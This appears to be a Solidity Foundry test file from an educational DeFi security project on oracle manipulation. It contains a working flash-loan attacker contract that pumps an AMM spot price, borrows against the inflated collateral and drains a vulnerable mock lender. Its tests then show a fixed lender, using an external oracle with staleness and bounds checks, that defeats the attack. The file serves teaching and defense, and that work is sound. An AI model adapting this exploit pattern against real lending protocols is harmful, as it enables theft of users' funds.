// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {MockERC20} from "../../src/common/MockERC20.sol";
import {FlashLender, IFlashBorrower} from "../../src/common/FlashLender.sol";
import {SimpleAMM} from "../../src/02-oracle-manipulation/SimpleAMM.sol";
import {VulnerableLending} from "../../src/02-oracle-manipulation/VulnerableLending.sol";
import {FixedLending} from "../../src/02-oracle-manipulation/FixedLending.sol";
import {MockPriceOracle} from "../../src/02-oracle-manipulation/MockPriceOracle.sol";

interface ILending {
    function deposit(uint256 amount) external;
    function borrow(uint256 amount) external;
    function maxBorrow(address user) external view returns (uint256);
}

/// @notice Single-transaction price manipulation:
///         flash-borrow USD -> dump it into the AMM for COL (COL spot price explodes)
///         -> post the COL as collateral -> borrow everything -> repay flash loan -> keep the rest.
contract OracleAttacker is IFlashBorrower {
    MockERC20 public immutable usd;
    MockERC20 public immutable col;
    SimpleAMM public immutable amm;
    ILending public immutable lending;
    FlashLender public immutable flash;

    constructor(MockERC20 usd_, MockERC20 col_, SimpleAMM amm_, ILending lending_, FlashLender flash_) {
        (usd, col, amm, lending, flash) = (usd_, col_, amm_, lending_, flash_);
    }

    function attack(uint256 loanAmount) external {
        flash.flashLoan(this, loanAmount, "");
    }

    function onFlashLoan(uint256 amount, bytes calldata) external {
        // 1. Pump: buy COL with the whole loan. Spot price of COL goes up ~100x.
        usd.approve(address(amm), amount);
        uint256 colBought = amm.swap(usd, amount, 0);

        // 2. Use the bought COL as collateral, valued at the manipulated spot price.
        col.approve(address(lending), colBought);
        lending.deposit(colBought);

        // 3. Borrow as much as the lender will give (capped by its liquidity).
        uint256 available = usd.balanceOf(address(lending));
        uint256 max = lending.maxBorrow(address(this));
        lending.borrow(max < available ? max : available);

        // 4. Repay the flash loan. Whatever is left is profit; the COL stays behind as bad collateral.
        //    (Repay what we have; if the attack was unprofitable the lender reverts with NotRepaid.)
        uint256 bal = usd.balanceOf(address(this));
        usd.transfer(address(flash), bal < amount ? bal : amount);
    }
}

contract OracleManipulationTest is Test {
    MockERC20 internal usd;
    MockERC20 internal col;
    SimpleAMM internal amm;
    FlashLender internal flash;
    MockPriceOracle internal oracle;

    uint256 internal constant LENDER_LIQUIDITY = 20_000_000 ether;
    uint256 internal constant FLASH_AMOUNT = 9_000_000 ether;

    function setUp() public {
        vm.warp(1_700_000_000);
        usd = new MockERC20("USD Stable", "USD", 18);
        col = new MockERC20("Collateral", "COL", 18);
        amm = new SimpleAMM(col, usd);
        flash = new FlashLender(usd);
        oracle = new MockPriceOracle();
        oracle.setPrice(1_000e8); // true market price: 1 COL = 1,000 USD

        // AMM: 1,000 COL / 1,000,000 USD  => spot price 1,000 USD (matches the market).
        col.mint(address(this), 1_000 ether);
        usd.mint(address(this), 1_000_000 ether);
        col.approve(address(amm), type(uint256).max);
        usd.approve(address(amm), type(uint256).max);
        amm.addLiquidity(1_000 ether, 1_000_000 ether);

        usd.mint(address(flash), 100_000_000 ether);
    }

    function test_exploit_spotPriceManipulation_drainsLender() public {
        VulnerableLending lending = new VulnerableLending(amm);
        usd.mint(address(lending), LENDER_LIQUIDITY);
        OracleAttacker attacker = new OracleAttacker(usd, col, amm, ILending(address(lending)), flash);

        attacker.attack(FLASH_AMOUNT);

        // Attacker started with 0 capital and keeps 11M USD after repaying the flash loan.
        uint256 profit = usd.balanceOf(address(attacker));
        assertEq(profit, LENDER_LIQUIDITY - FLASH_AMOUNT, "attacker profit = 11M USD");
        assertEq(usd.balanceOf(address(lending)), 0, "lender drained");

        // The collateral left behind (~900 COL) is worth ~0.9M at the true price vs 20M of debt.
        uint256 fairCollateralValue = lending.collateralOf(address(attacker)) * 1_000;
        assertLt(fairCollateralValue, lending.debtOf(address(attacker)) / 20, "debt > 20x real collateral");
    }

    function test_fix_externalOracle_attackUnprofitableAndReverts() public {
        FixedLending lending = new FixedLending(col, usd, oracle, 1 hours, 100e18, 100_000e18);
        usd.mint(address(lending), LENDER_LIQUIDITY);
        OracleAttacker attacker = new OracleAttacker(usd, col, amm, ILending(address(lending)), flash);

        // Borrow capacity is ~900 COL * $1,000 * 75% = ~$675k, far below the $9M flash loan,
        // so the attacker cannot repay and the whole transaction reverts.
        vm.expectRevert(FlashLender.NotRepaid.selector);
        attacker.attack(FLASH_AMOUNT);
    }

    function test_fix_manipulationDoesNotMovePrice() public {
        FixedLending lending = new FixedLending(col, usd, oracle, 1 hours, 100e18, 100_000e18);
        uint256 before = lending.price();
        usd.mint(address(this), FLASH_AMOUNT);
        amm.swap(usd, FLASH_AMOUNT, 0);
        assertGt(amm.spotPrice(), 90 * before, "AMM spot moved ~100x");
        assertEq(lending.price(), before, "lender price unchanged");
    }

    function test_fix_rejectsStaleOracle() public {
        FixedLending lending = new FixedLending(col, usd, oracle, 1 hours, 100e18, 100_000e18);
        vm.warp(block.timestamp + 2 hours);
        vm.expectRevert(FixedLending.StalePrice.selector);
        lending.price();
    }

    function test_fix_rejectsOutOfBoundsPrice() public {
        FixedLending lending = new FixedLending(col, usd, oracle, 1 hours, 100e18, 100_000e18);
        oracle.setPrice(1_000_000e8); // e.g. compromised / malfunctioning feed
        vm.expectRevert(FixedLending.PriceOutOfBounds.selector);
        lending.price();
        oracle.setPrice(0);
        vm.expectRevert(FixedLending.InvalidPrice.selector);
        lending.price();
    }
}
